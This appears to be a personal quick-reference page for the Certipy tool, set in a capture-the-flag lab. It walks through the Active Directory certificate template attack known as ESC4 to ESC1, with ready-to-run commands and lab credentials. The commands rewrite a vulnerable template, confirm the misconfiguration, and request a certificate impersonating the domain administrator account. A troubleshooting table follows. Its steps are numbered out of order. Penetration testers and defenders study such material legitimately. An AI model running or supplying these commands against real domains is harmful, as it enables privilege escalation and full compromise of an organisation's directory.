# 🎫  Certipy Quick Ref
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ QREF_HUB]]

## ESC4 → ESC1: Exploit Modified Certificate Template

> [!TLDR] **Objective:** Abuse dangerous certificate-template permissions (ESC4) to modify a template so it permits an enrollee-supplied identity and Client Authentication, then request a certificate for the target account.

### 2. Modify the Template

```bash
certipy-ad template \
-u 'ca_svc@sequel.htb' \
-p 'Password123!@#' \
-template 'DunderMifflinAuthentication' \
-write-default-configuration \
-dc-host 'dc01.sequel.htb' \
-dc-ip 10.129.232.128
```

Review the configuration changes before confirming the modification. Preserve the original configuration for restoration.

### 1. Verify the Vulnerable Configuration

```bash
certipy-ad find \
-u 'ca_svc@sequel.htb' \
-p 'Password123!@#' \
-dc-host 'dc01.sequel.htb' \
-dc-ip 10.129.232.128 \
-vulnerable -stdout
```

**Expected indicators:**

- `Enrollee Supplies Subject: True`
    
- `Client Authentication: True`
    
- ESC1 and ESC4 reported for the template
    
- The template is enabled on the target CA
    

### 3. Request the Target Certificate

```bash
certipy-ad req \
-u 'ca_svc@sequel.htb' \
-p 'Password123!@#' \
-ca 'sequel-DC01-CA' \
-template 'DunderMifflinAuthentication' \
-upn 'administrator@sequel.htb' \
-dns 'dc01.sequel.htb' \
-dc-host 'dc01.sequel.htb' \
-dc-ip 10.129.232.128 \
-target 'dc01.sequel.htb' \
-target-ip 10.129.232.128 \
-debug
```


### 4. Troubleshooting

|Error or symptom|Interpretation|
|---|---|
|`CERTSRV_E_SUBJECT_DNS_REQUIRED`|The CA rejected the request because it could not add the required DNS SAN.|
|`DNS resolution failed`|The configured resolver cannot resolve the requested name; specify the DC hostname and IP explicitly where appropriate.|
|RPC connection succeeds|The CA endpoint is reachable; this does not guarantee the request will be issued.|
|Certificate issued|Continue by inspecting the certificate and validating the resulting identity in the authorized lab.|

> [!WARNING] The DNS SAN (`-dns`) and UPN (`-upn`) serve different purposes. The UPN identifies the requested account; the DNS SAN supplies the DNS identity. Explicit DC and target parameters also remove ambiguity from name resolution.

### 5. Key Takeaway

**ESC4 is the template-permission weakness; ESC1 is the resulting certificate-template misconfiguration.** Verify the modified template, request the certificate, validate its contents, and restore the original template configuration when the lab is complete.


>[!NOTE] use -account to manage user or machine

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ QREF_HUB]]  ·  Manual home → [[README]]

